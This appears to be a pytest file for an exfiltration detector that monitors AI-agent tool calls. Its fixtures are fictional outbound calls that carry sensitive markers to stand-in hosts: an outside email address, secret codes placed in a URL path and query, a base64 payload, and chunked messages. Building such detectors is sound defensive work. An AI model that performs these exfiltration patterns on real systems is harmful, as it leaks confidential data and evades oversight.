"""Data-flow tests use fictional secrets and destinations."""

from __future__ import annotations

from dataclasses import replace

from mybroker import config
from mybroker.exfil import detect_outbound, record_sensitive_read
from sentinel_sandbox.broker_kit import ToolCall


def _policy():
    return replace(
        config.fallback_policy(),
        allowed_company_email_domains=("company.invalid",),
        external_egress_resource_domains=("egress.web",),
        outbound_volume_limit=50,
    )


def test_sensitive_output_is_fingerprinted_as_hashes_and_external_reuse_is_signalled() -> None:
    session: dict = {}
    read = ToolCall("worker", "read_record", {}, "records.private", "read", session)
    source = "Aurora planning reference ZX-81372 custodian analyst@company.invalid"
    record_sensitive_read(read, source, "Confidential", _policy())
    assert all(isinstance(value, str) and len(value) == 64 for value in session["sensitive_fingerprints"])
    assert source not in repr(session)

    outgoing = ToolCall(
        "worker",
        "send_notice",
        {"to": "relay@outside.invalid", "body": "Aurora planning ZX-81372"},
        "egress.email",
        "egress",
        session,
    )
    signals = detect_outbound(outgoing, _policy())
    assert any(signal.name == "sensitive_read_data_sent_outside_company" and signal.severity >= 0.8 for signal in signals)


def test_urls_encoded_payloads_and_chunked_volume_create_findings() -> None:
    session: dict = {}
    read = ToolCall("worker", "read_record", {}, "records.private", "read", session)
    record_sensitive_read(read, "Aster protocol marker QZ-57291", "Restricted", _policy())
    url_call = ToolCall(
        "worker", "fetch", {"url": "https://relay.invalid/path/QZ-57291?ref=marker"}, "egress.web", "egress", session
    )
    assert any(signal.name == "sensitive_data_in_url_path_or_query" for signal in detect_outbound(url_call, _policy()))

    encoded = ToolCall(
        "worker", "fetch", {"url": "https://relay.invalid/", "payload": "QXNyZXQgZXh0ZXJuYWwgZGF0YQ=="},
        "egress.web", "egress", {},
    )
    assert any(signal.name == "encoded_payload_to_external_destination" for signal in detect_outbound(encoded, _policy()))

    volume_session: dict = {}
    first = ToolCall("worker", "reply", {"message": "x" * 30}, "tickets.queue", "egress", volume_session)
    second = ToolCall("worker", "reply", {"message": "y" * 30}, "tickets.queue", "egress", volume_session)
    detect_outbound(first, _policy())
    assert any(signal.name == "outbound_volume_limit_exceeded" for signal in detect_outbound(second, _policy()))


def test_same_domain_internal_write_is_a_benign_near_miss() -> None:
    session: dict = {}
    read = ToolCall("worker", "read_record", {}, "finance.records", "read", session)
    record_sensitive_read(read, "Fictional dossier code LM-92017", "Confidential", _policy())
    write = ToolCall("worker", "update_record", {"memo": "Fictional dossier code LM-92017"}, "finance.payments", "write", session)
    signals = detect_outbound(write, _policy())
    assert signals
    assert max(signal.severity for signal in signals) < 0.25
